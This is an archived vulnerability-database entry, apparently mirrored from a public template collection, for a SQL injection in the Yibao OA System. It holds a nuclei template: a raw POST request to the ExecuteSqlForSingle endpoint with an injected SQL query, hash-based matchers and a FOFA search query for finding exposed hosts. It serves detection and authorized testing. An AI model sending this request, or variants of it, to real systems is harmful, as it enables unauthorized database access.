---
title: 'yibao-sqli: Yibao OA System - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Yibao OA System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/yibao-sqli.yaml
biupoc_url: https://poc.biu.life/ti/LDY3tVmK5ZNkQ_8rBJZ0WpVP9Vp_Ryh8ZHAKkGRZdGwfWO_3yPl7JXBTOohUNRqOgp1PZboyi0n5ecyQuJoI7g
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.7.2
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%98%93%E5%AE%9DOA/%E6%98%93%E5%AE%9DOA-ExecuteSqlForDataSet%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/adysec/POC/blob/main/wpoc/%E6%98%93%E5%AE%9DOA/%E6%98%93%E5%AE%9DOA-BasicService.asmx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2686486.html
- https://zone.ci/vulns/msec/307868.html
- https://blog.csdn.net/weixin_43567873/article/details/137506931
- https://github.com/adysec/POC/blob/main/wpoc/%E6%98%93%E5%AE%9DOA/%E6%98%93%E5%AE%9DOA%20ExecuteSqlForSingle%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-6630.html
- https://cn-sec.com/archives/2640670.html
- https://zone.ci/vulns/msec/307867.html
---

# yibao-sqli: Yibao OA System - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LDY3tVmK5ZNkQ_8rBJZ0WpVP9Vp_Ryh8ZHAKkGRZdGwfWO_3yPl7JXBTOohUNRqOgp1PZboyi0n5ecyQuJoI7g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Yibao OA System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Yibao OA System is vulnerable to SQL Injection.

## PoC

```yaml
id: yibao-sqli

info:
  name: Yibao OA System - SQL Injection
  author: DhiyaneshDK
  severity: high
  description: Yibao OA System is vulnerable to SQL Injection.
  metadata:
    verified: true
    max-request: 1
    fofa-query: product="顶讯科技-易宝OA系统"
  tags: yiboo,oa,sqli,vuln

variables:
  num: "999999999"

http:
  - raw:
      - |
        POST /api/system/ExecuteSqlForSingle HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        token=zxh&sql=select substring(sys.fn_sqlvarbasetostr(HashBytes('MD5','{{num}}')),3,32)&strParameters

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'data":"{{md5({{num}})}}'

      - type: word
        part: header
        words:
          - application/json

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100c68cd5a1584b88d2c2c2e8fa15af79737a7381848155256810050c244e1792ef022043a2dd2560c0e96abda3da76097bf3a05fb6ca02a7e5fae8449b4bdcaea6d14c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yibao-sqli-yibao-oa-system-sql-injection.yaml`](../../pocs/2025/2025_yibao-sqli-yibao-oa-system-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/yibao-sqli.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.7.2
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%98%93%E5%AE%9DOA/%E6%98%93%E5%AE%9DOA-ExecuteSqlForDataSet%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/adysec/POC/blob/main/wpoc/%E6%98%93%E5%AE%9DOA/%E6%98%93%E5%AE%9DOA-BasicService.asmx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2686486.html
- https://zone.ci/vulns/msec/307868.html
- https://blog.csdn.net/weixin_43567873/article/details/137506931
- https://github.com/adysec/POC/blob/main/wpoc/%E6%98%93%E5%AE%9DOA/%E6%98%93%E5%AE%9DOA%20ExecuteSqlForSingle%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-6630.html
- https://cn-sec.com/archives/2640670.html
- https://zone.ci/vulns/msec/307867.html
